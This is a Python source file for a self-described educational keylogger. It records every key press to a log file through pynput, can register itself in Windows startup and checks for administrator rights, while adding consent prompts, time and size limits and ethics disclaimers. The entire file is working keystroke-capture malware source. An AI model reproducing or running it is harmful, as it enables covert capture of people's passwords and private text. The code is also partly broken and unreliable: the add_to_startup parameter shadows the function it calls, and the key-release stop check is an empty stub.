#!/usr/bin/env python3
"""
Simple Keylogger - Educational Project
Use Ethically and Responsibly

This keylogger demonstrates:
- Keyboard event capture
- File logging
- Background operation
- Ethical programming practices

IMPORTANT: This is for EDUCATIONAL PURPOSES ONLY.
NEVER use without explicit permission.
"""

import os
import sys
import time
import signal
import argparse
import threading
from datetime import datetime

# Import our modules
from config import *
from utils import *

# Global variables
running = False
log_file = None
start_time = None

def signal_handler(signum, frame):
    """Handle interrupt signals gracefully"""
    print("\n🛑 Received interrupt signal. Stopping keylogger...")
    stop_keylogger()

def on_key_press(key):
    """
    Callback function for key press events
    Logs the key press to the specified file
    """
    global running, log_file
    
    if not running:
        return False
    
    try:
        # Check if log file size is within limits
        if not check_log_file_size(log_file):
            print(f"⚠️  Log file size limit reached ({MAX_LOG_SIZE_MB}MB). Stopping...")
            stop_keylogger()
            return False
        
        # Log the key press
        log_entry(key, log_file, INCLUDE_TIMESTAMP, INCLUDE_APPLICATION)
        
    except Exception as e:
        print(f"❌ Error in key press handler: {e}")
    
    return True

def on_key_release(key):
    """
    Callback function for key release events
    Currently not used but available for future enhancements
    """
    # Check for emergency stop combination
    if hasattr(key, 'char') and key.char == 'k':
        # Check if Ctrl+Alt are pressed (this is a simplified check)
        # In a real implementation, you'd need to track modifier keys
        pass
    
    return True

def emergency_stop_handler():
    """Handle emergency stop key combination"""
    global running
    try:
        import keyboard
        keyboard.wait(EMERGENCY_STOP_KEY)
        print(f"\n🛑 Emergency stop activated ({EMERGENCY_STOP_KEY})")
        stop_keylogger()
    except ImportError:
        print("⚠️  keyboard module not available for emergency stop")
    except Exception as e:
        print(f"❌ Error in emergency stop handler: {e}")

def stop_keylogger():
    """Stop the keylogger gracefully"""
    global running
    running = False
    
    print("\n🛑 Stopping keylogger...")
    
    # Revoke permission
    revoke_permission()
    
    # Remove from startup if requested
    if '--remove-startup' in sys.argv:
        remove_from_startup()
    
    print("✅ Keylogger stopped.")
    sys.exit(0)

def start_keylogger(log_filename=None, add_to_startup=False):
    """
    Start the keylogger with the specified settings
    """
    global running, log_file, start_time
    
    # Set up signal handlers
    signal.signal(signal.SIGINT, signal_handler)
    signal.signal(signal.SIGTERM, signal_handler)
    
    # Check permission
    if not check_permission():
        if not request_permission():
            print("❌ Permission denied. Exiting...")
            return False
    
    # Set up log file
    if log_filename:
        log_file = get_log_file_path(log_filename)
    else:
        log_file = get_log_file_path()
    
    # Create log directory if it doesn't exist
    os.makedirs(os.path.dirname(log_file), exist_ok=True)
    
    # Add to startup if requested
    if add_to_startup:
        add_to_startup()
    
    # Initialize keylogger
    try:
        from pynput import keyboard
        
        # Create listener
        listener = keyboard.Listener(
            on_press=on_key_press,
            on_release=on_key_release
        )
        
        # Start the listener
        listener.start()
        
        # Set global variables
        running = True
        start_time = time.time()
        
        # Start emergency stop handler in separate thread
        emergency_thread = threading.Thread(target=emergency_stop_handler, daemon=True)
        emergency_thread.start()
        
        # Print startup information
        print("\n" + "="*60)
        print("🎯 SIMPLE KEYLOGGER STARTED")
        print("="*60)
        print(f"📁 Log file: {log_file}")
        print(f"⏰ Started at: {format_timestamp()}")
        print(f"🛑 Emergency stop: {EMERGENCY_STOP_KEY}")
        print(f"⏹️  Normal stop: Ctrl+C")
        print("="*60)
        
        # Main loop
        try:
            while running:
                time.sleep(1)
                
                # Check session time limit
                if time.time() - start_time > MAX_SESSION_TIME:
                    print(f"⏰ Session time limit reached ({MAX_SESSION_TIME} seconds). Stopping...")
                    break
                
                # Print status every 30 seconds
                if int(time.time() - start_time) % 30 == 0:
                    print_status(log_file, start_time)
        
        except KeyboardInterrupt:
            print("\n🛑 Keyboard interrupt received.")
        
        finally:
            # Stop the listener
            listener.stop()
            listener.join()
        
        return True
        
    except ImportError:
        print("❌ Error: pynput library not found.")
        print("Please install it using: pip install pynput")
        return False
        
    except Exception as e:
        print(f"❌ Error starting keylogger: {e}")
        return False

def main():
    """Main function to handle command line arguments and start the keylogger"""
    
    parser = argparse.ArgumentParser(
        description="Simple Keylogger - Educational Project",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
⚠️  ETHICAL CONSIDERATIONS:
- This tool is for EDUCATIONAL PURPOSES ONLY
- NEVER use without explicit permission
- NEVER use for malicious purposes
- RESPECT privacy and legal boundaries

Examples:
  python keylogger.py                    # Basic usage
  python keylogger.py --log-file test.txt  # Custom log file
  python keylogger.py --startup          # Add to Windows startup
  python keylogger.py --stop             # Stop running keylogger
        """
    )
    
    parser.add_argument(
        '--log-file',
        type=str,
        help='Custom log file name'
    )
    
    parser.add_argument(
        '--startup',
        action='store_true',
        help='Add to Windows startup (Windows only)'
    )
    
    parser.add_argument(
        '--remove-startup',
        action='store_true',
        help='Remove from Windows startup'
    )
    
    parser.add_argument(
        '--stop',
        action='store_true',
        help='Stop running keylogger'
    )
    
    parser.add_argument(
        '--revoke',
        action='store_true',
        help='Revoke permission and exit'
    )
    
    args = parser.parse_args()
    
    # Handle special commands
    if args.stop:
        print("🛑 Stopping keylogger...")
        # This would require a more sophisticated approach to stop a running process
        print("⚠️  Use Ctrl+C to stop the running keylogger")
        return
    
    if args.revoke:
        revoke_permission()
        print("✅ Permission revoked.")
        return
    
    if args.remove_startup:
        remove_from_startup()
        return
    
    # Check if running as administrator (recommended for Windows)
    if os.name == 'nt':  # Windows
        try:
            import ctypes
            if not ctypes.windll.shell32.IsUserAnAdmin():
                print("⚠️  Warning: Not running as administrator.")
                print("Some features may not work properly.")
        except:
            pass
    
    # Start the keylogger
    success = start_keylogger(
        log_filename=args.log_file,
        add_to_startup=args.startup
    )
    
    if not success:
        sys.exit(1)

if __name__ == "__main__":
    main() 